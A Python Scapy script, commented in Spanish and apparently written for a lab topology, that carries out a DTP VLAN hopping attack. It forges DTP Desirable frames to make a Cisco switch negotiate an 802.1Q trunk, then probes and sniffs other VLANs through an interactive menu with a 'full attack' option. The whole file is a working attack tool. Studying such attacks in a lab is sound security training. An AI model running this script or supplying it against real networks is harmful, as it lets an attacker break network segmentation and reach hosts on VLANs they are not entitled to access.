#!/usr/bin/env python3
"""
=============================================================
  DTP VLAN Hopping Attack - Scapy Script
  Topología: parrot-1 --[ens33]--> SW1 --> R1 --> NAT1
  Objetivo:  Negociar troncal 802.1Q con SW1 vía DTP
             para acceder a VLANs adicionales del switch
=============================================================
  Ejecutar como root en parrot-1:
      sudo python3 dtp_vlan_hopping.py
=============================================================
"""

from scapy.all import *
from scapy.layers.l2 import Dot3, LLC, SNAP
import time
import sys
import argparse

# ─────────────────────────────────────────────
# CONFIGURACIÓN - Ajusta según tu entorno
# ─────────────────────────────────────────────
IFACE        = "ens33"          # Interfaz de parrot-1 hacia SW1
TARGET_VLANS = [1, 10, 20, 30, 100]  # VLANs a explorar tras el trunk
DTP_MULTICAST = "01:00:0c:cc:cc:cc"  # MAC destino DTP/VTP/CDP de Cisco

# ─────────────────────────────────────────────
# DTP - Dynamic Trunking Protocol
# OUI Cisco: 0x00000c  |  PID DTP: 0x2004
# ─────────────────────────────────────────────

def build_dtp_desirable():
    """
    Construye un frame DTP con TLVs que negocian modo DESIRABLE.
    Esto hace que el switch cambie el puerto a modo trunk (802.1Q).
    """
    src_mac = get_if_hwaddr(IFACE)

    # TLV Type 0x0001 - Domain (vacío = any domain)
    tlv_domain  = b'\x00\x01\x00\x04'

    # TLV Type 0x0002 - Status: 0x03 = Desirable (solicita trunk)
    #   0x01 = OFF | 0x02 = ON (forced) | 0x03 = Desirable | 0x04 = Auto
    tlv_status  = b'\x00\x02\x00\x05\x03'

    # TLV Type 0x0003 - DTP Type: 0xa5 = 802.1Q
    tlv_type    = b'\x00\x03\x00\x05\xa5'

    # TLV Type 0x0004 - Neighbor (nuestra MAC)
    mac_bytes   = bytes.fromhex(src_mac.replace(":", ""))
    tlv_neighbor = b'\x00\x04\x00\x0a' + mac_bytes

    dtp_payload = (
        b'\x01'           # DTP Version 1
        + tlv_domain
        + tlv_status
        + tlv_type
        + tlv_neighbor
    )

    # Frame: Ethernet 802.3 → LLC → SNAP → DTP
    frame = (
        Dot3(dst=DTP_MULTICAST, src=src_mac)
        / LLC(dsap=0xaa, ssap=0xaa, ctrl=0x03)
        / SNAP(OUI=0x00000c, code=0x2004)
        / Raw(load=dtp_payload)
    )
    return frame


def send_dtp_attack(count=5, interval=1.0):
    """Envía frames DTP Desirable repetidamente para forzar la negociación trunk."""
    print(f"\n[*] Interfaz de ataque : {IFACE}")
    print(f"[*] MAC origen         : {get_if_hwaddr(IFACE)}")
    print(f"[*] MAC destino (DTP)  : {DTP_MULTICAST}")
    print(f"[*] Enviando {count} frames DTP Desirable...\n")

    frame = build_dtp_desirable()
    frame.show2()

    for i in range(1, count + 1):
        sendp(frame, iface=IFACE, verbose=False)
        print(f"  [+] Frame DTP #{i} enviado")
        time.sleep(interval)

    print("\n[✓] Frames DTP enviados. Espera ~30s a que el switch negocie el trunk.")


# ─────────────────────────────────────────────
# PASO 2: Enviar tráfico etiquetado 802.1Q
# tras establecer el trunk
# ─────────────────────────────────────────────

def send_tagged_probe(vlan_id, dst_ip="192.168.1.1"):
    """
    Envía un frame ARP/ICMP con etiqueta 802.1Q hacia la VLAN objetivo.
    Útil para descubrir hosts en otras VLANs una vez establecido el trunk.
    """
    src_mac = get_if_hwaddr(IFACE)
    print(f"\n[*] Enviando probe ARP etiquetado → VLAN {vlan_id} | dst {dst_ip}")

    pkt = (
        Ether(src=src_mac, dst="ff:ff:ff:ff:ff:ff")
        / Dot1Q(vlan=vlan_id)
        / ARP(op=1, hwsrc=src_mac, pdst=dst_ip)
    )
    sendp(pkt, iface=IFACE, verbose=False)
    print(f"  [+] ARP enviado a VLAN {vlan_id} ({dst_ip})")


def scan_vlans(vlans=TARGET_VLANS):
    """Escanea múltiples VLANs enviando ARP broadcasts etiquetados."""
    print(f"\n[*] Escaneando VLANs: {vlans}")
    print("[!] Asegúrate de que el trunk ya está negociado antes de continuar.\n")
    for vid in vlans:
        send_tagged_probe(vlan_id=vid, dst_ip="192.168.{}.1".format(vid))
        time.sleep(0.5)


# ─────────────────────────────────────────────
# SNIFFING: Capturar frames 802.1Q entrantes
# ─────────────────────────────────────────────

def sniff_dot1q(timeout=30):
    """Captura tráfico 802.1Q para identificar VLANs activas."""
    print(f"\n[*] Escuchando frames 802.1Q en {IFACE} por {timeout}s...")
    vlans_found = set()

    def process(pkt):
        if pkt.haslayer(Dot1Q):
            vlan = pkt[Dot1Q].vlan
            if vlan not in vlans_found:
                vlans_found.add(vlan)
                src = pkt[Ether].src
                print(f"  [!] VLAN detectada: {vlan:4d}  |  src MAC: {src}")

    sniff(iface=IFACE, prn=process, timeout=timeout, store=False)

    if vlans_found:
        print(f"\n[✓] VLANs descubiertas: {sorted(vlans_found)}")
    else:
        print("\n[-] No se detectaron frames 802.1Q. ¿El trunk está activo?")
    return vlans_found


# ─────────────────────────────────────────────
# MENÚ PRINCIPAL
# ─────────────────────────────────────────────

def banner():
    print("""
╔══════════════════════════════════════════════════════════╗
║          DTP VLAN Hopping Attack  -  Scapy               ║
║   parrot-1  →  SW1  →  R1  →  NAT1                       ║
╠══════════════════════════════════════════════════════════╣
║  [1] Enviar frames DTP Desirable (negociar trunk)        ║
║  [2] Escanear VLANs con ARP etiquetado (post-trunk)      ║
║  [3] Sniffing de frames 802.1Q                           ║
║  [4] Ataque completo (1 → esperar → 2 + 3)               ║
║  [q] Salir                                               ║
╚══════════════════════════════════════════════════════════╝
""")


def main():
    if os.geteuid() != 0:
        print("[!] Este script requiere privilegios root (sudo).")
        sys.exit(1)

    banner()
    while True:
        opcion = input("Selecciona opción > ").strip().lower()

        if opcion == "1":
            n = int(input("  Número de frames DTP a enviar [5]: ") or "5")
            send_dtp_attack(count=n)

        elif opcion == "2":
            vlans_input = input(f"  VLANs a escanear [{','.join(map(str,TARGET_VLANS))}]: ").strip()
            vlans = [int(v) for v in vlans_input.split(",")] if vlans_input else TARGET_VLANS
            scan_vlans(vlans)

        elif opcion == "3":
            t = int(input("  Tiempo de sniffing en segundos [30]: ") or "30")
            sniff_dot1q(timeout=t)

        elif opcion == "4":
            print("\n[*] FASE 1: Negociación DTP...")
            send_dtp_attack(count=5)
            print("\n[*] Esperando 30 segundos para que el switch negocie el trunk...")
            time.sleep(30)
            print("\n[*] FASE 2: Sniffing paralelo + escaneo de VLANs...")
            sniff_dot1q(timeout=15)
            scan_vlans()

        elif opcion in ("q", "quit", "exit"):
            print("[*] Saliendo.")
            break
        else:
            print("[!] Opción inválida.")


if __name__ == "__main__":
    main()